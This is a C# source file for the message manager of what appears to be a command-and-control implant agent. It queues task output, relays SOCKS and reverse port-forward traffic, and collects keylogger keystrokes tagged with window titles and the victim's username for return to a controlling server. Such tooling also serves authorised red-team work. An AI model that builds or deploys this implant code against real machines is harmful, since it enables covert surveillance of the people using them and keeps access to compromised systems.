using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;
using System.Collections.Concurrent;
using System.Text;
using System.Text.Json;

namespace Agent.Managers
{
    public class MessageManager : IMessageManager
    {
        public const int DefaultMaxBufferedBytesPerConnection = 2 * 1024 * 1024;
        public const long DefaultMaxTotalBufferedBytes = 16 * 1024 * 1024;
        public const int DefaultMaxDrainBytes = 1_572_864;

        private readonly ConcurrentDictionary<string, TaskResponse> responseResults = new();
        private readonly ConcurrentQueue<string> responseStrings = new();
        private readonly DatagramBufferMap socksOut = new();
        private readonly DatagramBufferMap rpfwdOut = new();
        private readonly ConcurrentQueue<InteractMessage> interactiveOut = new();
        private readonly ConcurrentQueue<DelegateMessage> delegateMessages = new();
        private readonly ConcurrentDictionary<string, ServerJob> activeJobs = new();
        private bool stdOutIsMonitored = false;
        private string monitoring_task = string.Empty;
        private TextWriter? origStdOut;
        private string klTask = string.Empty;
        private readonly object klLock = new();
        private readonly object responseUpdateLock = new();
        private readonly object datagramUpdateLock = new();
        private readonly object signalLock = new();
        private readonly Dictionary<string, Keylogs> klLogs = new();
        private ILogger logger { get; set; }

        private long totalBufferedBytes;
        private long lastProxyActivityTicks;
        private bool drainRpfwdFirst;
        private TaskCompletionSource<bool> backpressureSignal = CreateSignal();
        private TaskCompletionSource<bool> responseSignal = CreateSignal();
        private TaskCompletionSource<bool> proxySignal = CreateSignal();

        public int MaxBufferedBytesPerConnection { get; set; } = DefaultMaxBufferedBytesPerConnection;
        public long MaxTotalBufferedBytes { get; set; } = DefaultMaxTotalBufferedBytes;
        public int MaxDrainBytes { get; set; } = DefaultMaxDrainBytes;

        public MessageManager(ILogger logger)
        {
            this.logger = logger;
        }

        public void AddKeystroke(string window_title, string task_id, string key)
        {
            lock (klLock)
            {
                if (string.IsNullOrEmpty(klTask))
                {
                    klTask = task_id;
                }

                if (!klLogs.TryGetValue(window_title, out var keylog))
                {
                    keylog = new Keylogs()
                    {
                        window_title = window_title,
                        user = Environment.UserName,
                        builder = new StringBuilder()
                    };
                    klLogs[window_title] = keylog;
                }

                keylog.builder.Append(key);
            }

            SignalResponsesAvailable();
        }

        public void AddDelegateMessage(DelegateMessage dm)
        {
            if (dm is null)
            {
                return;
            }
            this.delegateMessages.Enqueue(dm);
            SignalResponsesAvailable();
        }

        public void AddInteractMessage(InteractMessage im)
        {
            if (im is null)
            {
                return;
            }
            this.interactiveOut.Enqueue(im);
            SignalResponsesAvailable();
        }

        public void AddDatagram(DatagramSource source, ServerDatagram dg)
        {
            if (dg is null)
            {
                return;
            }

            if (dg.bdata is { Length: > 0 })
            {
                AddDatagram(source, dg.server_id, dg.bdata.AsSpan(), dg.exit);
                return;
            }

            if (!string.IsNullOrEmpty(dg.data))
            {
                byte[] decoded = Misc.Base64DecodeToByteArray(dg.data);
                AddDatagram(source, dg.server_id, decoded.AsSpan(), dg.exit);
                return;
            }

            AddDatagram(source, dg.server_id, ReadOnlySpan<byte>.Empty, dg.exit);
        }

        public void AddDatagram(DatagramSource source, int serverId, ReadOnlySpan<byte> data, bool exit)
        {
            DatagramBufferMap? map = GetMap(source);
            if (map is null)
            {
                return;
            }

            lock (datagramUpdateLock)
            {
                int added = map.Append(serverId, data, exit);
                totalBufferedBytes += added;
            }

            NotifyProxyActivity();
            SignalResponsesAvailable();
        }

        public ValueTask WaitForBackpressureAsync(DatagramSource source, int serverId, CancellationToken cancellationToken)
        {
            DatagramBufferMap? map = GetMap(source);
            if (map is null)
            {
                return ValueTask.CompletedTask;
            }

            Task? waitTask = null;
            lock (datagramUpdateLock)
            {
                if (IsBackpressuredLocked(map, serverId))
                {
                    waitTask = backpressureSignal.Task;
                }
            }

            if (waitTask is null)
            {
                return ValueTask.CompletedTask;
            }

            return WaitForBackpressureSlowAsync(map, serverId, waitTask, cancellationToken);
        }

        public async Task WaitForResponsesAsync(TimeSpan timeout, CancellationToken cancellationToken)
        {
            if (timeout <= TimeSpan.Zero || HasResponses())
            {
                return;
            }

            Task signalTask;
            lock (signalLock)
            {
                signalTask = responseSignal.Task;
            }

            if (HasResponses())
            {
                return;
            }

            try
            {
                await signalTask.WaitAsync(timeout, cancellationToken).ConfigureAwait(false);
            }
            catch (TimeoutException)
            {
            }
        }

        public async Task WaitForProxyDataAsync(TimeSpan timeout, CancellationToken cancellationToken)
        {
            if (timeout <= TimeSpan.Zero || HasPendingProxyDatagrams())
            {
                return;
            }

            Task signalTask;
            lock (signalLock)
            {
                signalTask = proxySignal.Task;
            }

            if (HasPendingProxyDatagrams())
            {
                return;
            }

            try
            {
                await signalTask.WaitAsync(timeout, cancellationToken).ConfigureAwait(false);
            }
            catch (TimeoutException)
            {
            }
        }

        public bool HasActiveProxyTraffic(int idleWindowMs = 5000)
        {
            if (HasPendingProxyDatagrams())
            {
                return true;
            }

            long lastTicks = Volatile.Read(ref lastProxyActivityTicks);
            return lastTicks != 0 && (Environment.TickCount64 - lastTicks) < idleWindowMs;
        }

        public void NotifyProxyActivity()
        {
            Volatile.Write(ref lastProxyActivityTicks, Environment.TickCount64);
            SignalProxyAvailable();
        }

        public void AddTaskResponse(ITaskResponse res)
        {
            if (res is null)
            {
                return;
            }

            if (res.GetType() == typeof(TaskResponse))
            {
                AddTaskResponse((TaskResponse)res);
                return;
            }

            if (res.completed && !string.IsNullOrEmpty(res.task_id))
            {
                activeJobs.TryRemove(res.task_id, out _);
            }
            this.responseStrings.Enqueue(res.ToJson());
            SignalResponsesAvailable();
        }

        private void AddTaskResponse(TaskResponse res)
        {
            if (string.IsNullOrEmpty(res.task_id))
            {
                this.responseStrings.Enqueue(res.ToJson());
                SignalResponsesAvailable();
                return;
            }

            lock (responseUpdateLock)
            {
                if (!responseResults.TryGetValue(res.task_id, out var existingValue))
                {
                    responseResults[res.task_id] = res;
                    SignalResponsesAvailable();
                    return;
                }

                if (!string.IsNullOrEmpty(res.user_output))
                {
                    existingValue.user_output = string.IsNullOrEmpty(existingValue.user_output)
                        ? res.user_output
                        : $"{existingValue.user_output}{Environment.NewLine}{res.user_output}";
                }

                existingValue.completed |= res.completed;
                if (!string.IsNullOrEmpty(res.status))
                {
                    existingValue.status = res.status;
                }

                if (!string.IsNullOrEmpty(res.file_id))
                {
                    existingValue.file_id = res.file_id;
                }

                if (res.process_response is { Count: > 0 })
                {
                    existingValue.process_response ??= new Dictionary<string, string>();

                    foreach (var kvp in res.process_response)
                    {
                        if (existingValue.process_response.TryGetValue(kvp.Key, out var existingValueString))
                        {
                            existingValue.process_response[kvp.Key] = $"{existingValueString}{Environment.NewLine}{kvp.Value}";
                        }
                        else
                        {
                            existingValue.process_response[kvp.Key] = kvp.Value;
                        }
                    }
                }
            }

            SignalResponsesAvailable();
        }

        public void AddTaskResponse(string res)
        {
            if (!string.IsNullOrWhiteSpace(res))
            {
                responseStrings.Enqueue(res);
                SignalResponsesAvailable();
            }
        }

        public List<string> GetTaskResponses()
        {
            var returnResults = new List<string>();

            List<TaskResponse> drainedResponses;
            lock (responseUpdateLock)
            {
                drainedResponses = new List<TaskResponse>(responseResults.Count);
                foreach (var key in responseResults.Keys)
                {
                    if (responseResults.TryRemove(key, out var response))
                    {
                        drainedResponses.Add(response);
                    }
                }
            }

            foreach (var response in drainedResponses)
            {
                if (response.completed)
                {
                    activeJobs.TryRemove(response.task_id, out _);
                }
                returnResults.Add(response.ToJson());
            }

            while (responseStrings.TryDequeue(out var raw))
            {
                returnResults.Add(raw);
            }

            KeyPressTaskResponse? keyPressResponse = null;
            lock (klLock)
            {
                if (!string.IsNullOrEmpty(klTask) && klLogs.Count > 0)
                {
                    keyPressResponse = new KeyPressTaskResponse
                    {
                        task_id = klTask,
                        keylogs = klLogs.Values.ToList(),
                    };
                    keyPressResponse.Prepare();
                    klLogs.Clear();
                }
            }

            if (keyPressResponse is not null)
            {
                returnResults.Add(keyPressResponse.ToJson());
            }

            return returnResults;
        }

        public void Write(string? output, string task_id, bool completed, string status)
        {
            lock (responseUpdateLock)
            {
                if (!responseResults.TryGetValue(task_id, out var existingResponse))
                {
                    responseResults[task_id] = new TaskResponse
                    {
                        user_output = output,
                        completed = completed,
                        status = status,
                        task_id = task_id
                    };
                    SignalResponsesAvailable();
                    return;
                }

                existingResponse.user_output += output;
                existingResponse.completed |= completed;

                if (!string.IsNullOrEmpty(status))
                {
                    existingResponse.status = status;
                }
            }

            SignalResponsesAvailable();
        }

        public void Write(string? output, string task_id, bool completed)
        {
            this.Write(output, task_id, completed, "");
        }

        public void WriteLine(string? output, string task_id, bool completed, string status)
        {
            string line = output + Environment.NewLine;
            lock (responseUpdateLock)
            {
                if (!responseResults.TryGetValue(task_id, out var existingResponse))
                {
                    responseResults[task_id] = new TaskResponse
                    {
                        user_output = line,
                        completed = completed,
                        status = status,
                        task_id = task_id
                    };
                    SignalResponsesAvailable();
                    return;
                }

                existingResponse.user_output += line;
                existingResponse.completed |= completed;

                if (!string.IsNullOrEmpty(status))
                {
                    existingResponse.status = status;
                }
            }

            SignalResponsesAvailable();
        }

        public void WriteLine(string? output, string task_id, bool completed)
        {
            WriteLine(output, task_id, completed, "");
        }

        public void AddJob(ServerJob job)
        {
            this.activeJobs.TryAdd(job.task.id, job);
        }

        public bool TryGetJob(string task_id, out ServerJob? job)
        {
            return this.activeJobs.TryGetValue(task_id, out job);
        }

        public Dictionary<string, ServerJob> GetJobs()
        {
            return this.activeJobs.ToDictionary(kvp => kvp.Key, kvp => kvp.Value, this.activeJobs.Comparer);
        }

        public void CompleteJob(string task_id)
        {
            activeJobs.TryRemove(task_id, out _);
        }

        public string GetAgentResponseString()
        {
            var delegates = new List<DelegateMessage>();
            while (delegateMessages.TryDequeue(out var dm))
            {
                delegates.Add(dm);
            }

            var interactive = new List<InteractMessage>();
            while (interactiveOut.TryDequeue(out var im))
            {
                interactive.Add(im);
            }

            (List<ServerDatagram>? socks, List<ServerDatagram>? rpfwd) = DrainAllDatagrams();

            GetTasking gt = new GetTasking()
            {
                action = "get_tasking",
                tasking_size = -1,
                delegates = delegates.Count > 0 ? delegates : null,
                socks = socks,
                responses = this.GetTaskResponses(),
                rpfwd = rpfwd,
                interactive = interactive.Count > 0 ? interactive : null,
            };

            return JsonSerializer.Serialize(gt, GetTaskingJsonContext.Default.GetTasking);
        }

        public bool HasResponses()
        {
            bool hasKeylogs;
            lock (klLock)
            {
                hasKeylogs = !string.IsNullOrEmpty(klTask) && klLogs.Count > 0;
            }

            return !this.responseResults.IsEmpty
                || !this.responseStrings.IsEmpty
                || !this.delegateMessages.IsEmpty
                || HasPendingProxyDatagrams()
                || !this.interactiveOut.IsEmpty
                || hasKeylogs;
        }

        public bool CaptureStdOut(string task_id)
        {
            if (stdOutIsMonitored)
            {
                return false;
            }

            origStdOut = Console.Out;
            monitoring_task = task_id;
            stdOutIsMonitored = true;
            return true;
        }

        public bool ReleaseStdOut()
        {
            stdOutIsMonitored = false;
            if (origStdOut is not null)
            {
                Console.SetOut(origStdOut);
                origStdOut = null;
            }
            return true;
        }

        public bool StdIsBusy()
        {
            return stdOutIsMonitored;
        }

        public Task<string> GetStdOut()
        {
            return Task.FromResult(string.Empty);
        }

        private (List<ServerDatagram>? Socks, List<ServerDatagram>? Rpfwd) DrainAllDatagrams()
        {
            List<DetachedDatagram>? detachedSocks = null;
            List<DetachedDatagram>? detachedRpfwd = null;
            TaskCompletionSource<bool>? signalToRelease = null;

            lock (datagramUpdateLock)
            {
                int remainingBudget = MaxDrainBytes;
                int drainedBytes = 0;

                if (drainRpfwdFirst)
                {
                    if (!rpfwdOut.IsEmpty)
                    {
                        detachedRpfwd = new List<DetachedDatagram>();
                        drainedBytes += rpfwdOut.Drain(ref remainingBudget, detachedRpfwd);
                    }

                    if (!socksOut.IsEmpty)
                    {
                        detachedSocks = new List<DetachedDatagram>();
                        drainedBytes += socksOut.Drain(ref remainingBudget, detachedSocks);
                    }
                }
                else
                {
                    if (!socksOut.IsEmpty)
                    {
                        detachedSocks = new List<DetachedDatagram>();
                        drainedBytes += socksOut.Drain(ref remainingBudget, detachedSocks);
                    }

                    if (!rpfwdOut.IsEmpty)
                    {
                        detachedRpfwd = new List<DetachedDatagram>();
                        drainedBytes += rpfwdOut.Drain(ref remainingBudget, detachedRpfwd);
                    }
                }

                drainRpfwdFirst = !drainRpfwdFirst;

                if (drainedBytes > 0)
                {
                    totalBufferedBytes = Math.Max(0, totalBufferedBytes - drainedBytes);
                    signalToRelease = backpressureSignal;
                    backpressureSignal = CreateSignal();
                }
            }

            signalToRelease?.TrySetResult(true);

            // Base64 encoding and ArrayPool returns happen strictly OUTSIDE the lock.
            List<ServerDatagram>? encodedSocks = EncodeDetached(detachedSocks);
            List<ServerDatagram>? encodedRpfwd = EncodeDetached(detachedRpfwd);
            return (encodedSocks, encodedRpfwd);
        }

        private static List<ServerDatagram>? EncodeDetached(List<DetachedDatagram>? detached)
        {
            if (detached is null || detached.Count == 0)
            {
                return null;
            }

            var result = new List<ServerDatagram>(detached.Count);
            foreach (DetachedDatagram item in detached)
            {
                result.Add(item.EncodeAndRelease());
            }

            return result;
        }

        private async ValueTask WaitForBackpressureSlowAsync(
            DatagramBufferMap map,
            int serverId,
            Task initialWaitTask,
            CancellationToken cancellationToken)
        {
            Task currentWait = initialWaitTask;
            while (true)
            {
                await currentWait.WaitAsync(cancellationToken).ConfigureAwait(false);
                lock (datagramUpdateLock)
                {
                    if (!IsBackpressuredLocked(map, serverId))
                    {
                        return;
                    }

                    currentWait = backpressureSignal.Task;
                }
            }
        }

        private bool IsBackpressuredLocked(DatagramBufferMap map, int serverId)
        {
            return totalBufferedBytes >= MaxTotalBufferedBytes
                || map.GetBufferedBytes(serverId) >= MaxBufferedBytesPerConnection;
        }

        private bool HasPendingProxyDatagrams()
        {
            lock (datagramUpdateLock)
            {
                return !socksOut.IsEmpty || !rpfwdOut.IsEmpty;
            }
        }

        private DatagramBufferMap? GetMap(DatagramSource source)
        {
            return source switch
            {
                DatagramSource.Socks5 => socksOut,
                DatagramSource.RPortFwd => rpfwdOut,
                _ => null
            };
        }

        private void SignalResponsesAvailable()
        {
            TaskCompletionSource<bool> toComplete;
            lock (signalLock)
            {
                toComplete = responseSignal;
                responseSignal = CreateSignal();
            }

            toComplete.TrySetResult(true);
        }

        private void SignalProxyAvailable()
        {
            TaskCompletionSource<bool> toComplete;
            lock (signalLock)
            {
                toComplete = proxySignal;
                proxySignal = CreateSignal();
            }

            toComplete.TrySetResult(true);
        }

        private static TaskCompletionSource<bool> CreateSignal()
        {
            return new TaskCompletionSource<bool>(TaskCreationOptions.RunContinuationsAsynchronously);
        }
    }
}
